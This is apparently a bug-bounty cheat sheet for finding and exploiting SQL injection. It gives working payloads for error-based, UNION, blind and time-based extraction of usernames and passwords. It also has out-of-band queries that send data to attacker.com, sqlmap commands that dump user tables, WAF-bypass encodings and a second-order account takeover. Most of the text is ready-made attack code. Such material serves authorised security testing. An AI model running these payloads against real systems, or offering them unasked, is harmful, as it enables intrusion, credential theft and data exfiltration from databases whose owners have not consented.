# Hunt: SQL Injection

## Entry Points

**Always test these first:**
- Login forms (username, password)
- Search boxes
- Numeric ID parameters (`?id=1`)
- ORDER BY / sort parameters
- Filter parameters (`?category=electronics`)
- Cookie values used in queries
- HTTP headers (User-Agent, Referer, X-Forwarded-For)
- JSON body parameters
- XML input

## Detection

### Quick Canary Tests
```sql
'               -- Single quote (causes error in MySQL/MSSQL/Oracle)
''              -- Double single quote (error recovery test)
`               -- Backtick (MySQL)
")              -- Close paren
1'1             -- Concatenation test
1 AND 1=1       -- Boolean true
1 AND 1=2       -- Boolean false (page changes = blind SQLi)
1' AND '1'='1   -- Boolean in string context
SLEEP(5)        -- Time delay (MySQL)
1;WAITFOR DELAY '0:0:5'-- -- Time delay (MSSQL)
```

### Error-Based Detection
```sql
-- MySQL errors to watch for
"You have an error in your SQL syntax"
"Warning: mysql_"
"ERROR 1064"
"Unclosed quotation mark"

-- PostgreSQL
"ERROR: unterminated quoted string"
"pg_query(): Query failed"

-- MSSQL
"Unclosed quotation mark after the character string"
"Incorrect syntax near"

-- Oracle
"ORA-01756: quoted string not properly terminated"
"ORA-00933: SQL command not properly ended"
```

## Exploitation Types

### 1. Error-Based SQLi (MySQL)
```sql
-- Extract DB name
' AND extractvalue(1,concat(0x7e,database())) --
' AND updatexml(1,concat(0x7e,database()),1) --

-- Extract tables
' AND extractvalue(1,concat(0x7e,(SELECT table_name FROM information_schema.tables WHERE table_schema=database() LIMIT 0,1))) --

-- Extract columns
' AND extractvalue(1,concat(0x7e,(SELECT column_name FROM information_schema.columns WHERE table_name='users' LIMIT 0,1))) --

-- Extract data
' AND extractvalue(1,concat(0x7e,(SELECT concat(username,0x3a,password) FROM users LIMIT 0,1))) --
```

### 2. UNION-Based SQLi
```sql
-- Step 1: Find column count
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--  ← error means 2 columns

-- Step 2: Find visible column
' UNION SELECT NULL,NULL--
' UNION SELECT 'a',NULL--
' UNION SELECT NULL,'a'--

-- Step 3: Extract data
' UNION SELECT username,password FROM users--
' UNION SELECT table_name,NULL FROM information_schema.tables--
```

### 3. Blind Boolean-Based SQLi
```sql
-- True condition (normal page)
' AND 1=1--

-- False condition (changed page)
' AND 1=2--

-- Extract data character by character
' AND SUBSTRING(username,1,1)='a' FROM users WHERE id=1--
' AND ASCII(SUBSTRING(database(),1,1))>96--

-- Extract DB name (binary search)
' AND ASCII(SUBSTRING(database(),1,1))>97--  → true
' AND ASCII(SUBSTRING(database(),1,1))>112-- → false
-- So first char is between 97-112, continue bisecting
```

### 4. Time-Based Blind SQLi
```sql
-- MySQL
' AND SLEEP(5)--
' AND IF(1=1,SLEEP(5),0)--
' AND IF(SUBSTRING(database(),1,1)='a',SLEEP(5),0)--

-- MSSQL
'; WAITFOR DELAY '0:0:5'--
'; IF (SELECT COUNT(*) FROM users)>0 WAITFOR DELAY '0:0:5'--

-- PostgreSQL
'; SELECT pg_sleep(5)--
'; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--

-- Oracle
'; SELECT CASE WHEN (1=1) THEN dbms_pipe.receive_message('a',5) ELSE NULL END FROM DUAL--
```

### 5. Out-of-Band SQLi
```sql
-- MySQL (if FILE privilege)
' UNION SELECT load_file('\\\\attacker.com\\share\\file')--

-- MSSQL xp_dirtree
'; EXEC xp_dirtree '\\attacker.com\share'--

-- Oracle UTL_HTTP
'; SELECT UTL_HTTP.REQUEST('http://attacker.com/'||(SELECT user FROM dual)) FROM dual--
```

## sqlmap Usage

```bash
# Basic test
sqlmap -u "https://target.com/page?id=1" --batch

# With auth cookie
sqlmap -u "https://target.com/page?id=1" --cookie="session=abc123" --batch

# POST data
sqlmap -u "https://target.com/login" --data="username=admin&password=test" --batch

# Specific parameter
sqlmap -u "https://target.com/page?id=1&page=2" -p id --batch

# Full exploitation
sqlmap -u "https://target.com/page?id=1" --batch --dbs
sqlmap -u "https://target.com/page?id=1" --batch -D target_db --tables
sqlmap -u "https://target.com/page?id=1" --batch -D target_db -T users --dump

# Level and risk (higher = more aggressive)
sqlmap -u "https://target.com/page?id=1" --level=5 --risk=3

# WAF bypass
sqlmap -u "https://target.com/page?id=1" --tamper=space2comment,charencode --batch

# From Burp request file
sqlmap -r request.txt --batch
```

## WAF Bypass for Manual Testing

```sql
-- Space bypass
/**/UNION/**/SELECT/**/
UNION%09SELECT
UNION%0ASELECT
UNION%0DSELECT

-- Case variation
uNiOn SeLeCt
UnIoN SeLeCt

-- Comment injection
UN/**/ION SEL/**/ECT
UN/*!32302ION*/ SEL/*!32302ECT*/

-- URL encoding
%55NION %53ELECT  (U=55, S=53 in hex)

-- MySQL specific
UNION SELECT /*!*/

-- Double query (MySQL specific second-order)
'; INSERT INTO logs SELECT password FROM users;--
```

## Second-Order SQLi

The injection is stored and executed later:

```
Step 1: Register with username: admin'--
Step 2: Username stored (safely) in DB
Step 3: Change password → query built as:
  UPDATE users SET password='new' WHERE username='admin'--'
Step 4: Updates admin's password!
```

Look for: registration → profile update, stored data → later query construction.

## Severity Calibration

| Scenario | Severity |
|----------|----------|
| SQLi → Full DB dump (users, passwords) | Critical |
| SQLi → RCE via xp_cmdshell / INTO OUTFILE | Critical |
| SQLi → Auth bypass (login as admin) | Critical |
| SQLi → Data exfil (PII, financial) | High |
| Blind SQLi (confirmed, data extraction possible) | High |
| Error-based (leaks DB version/structure) | Medium |
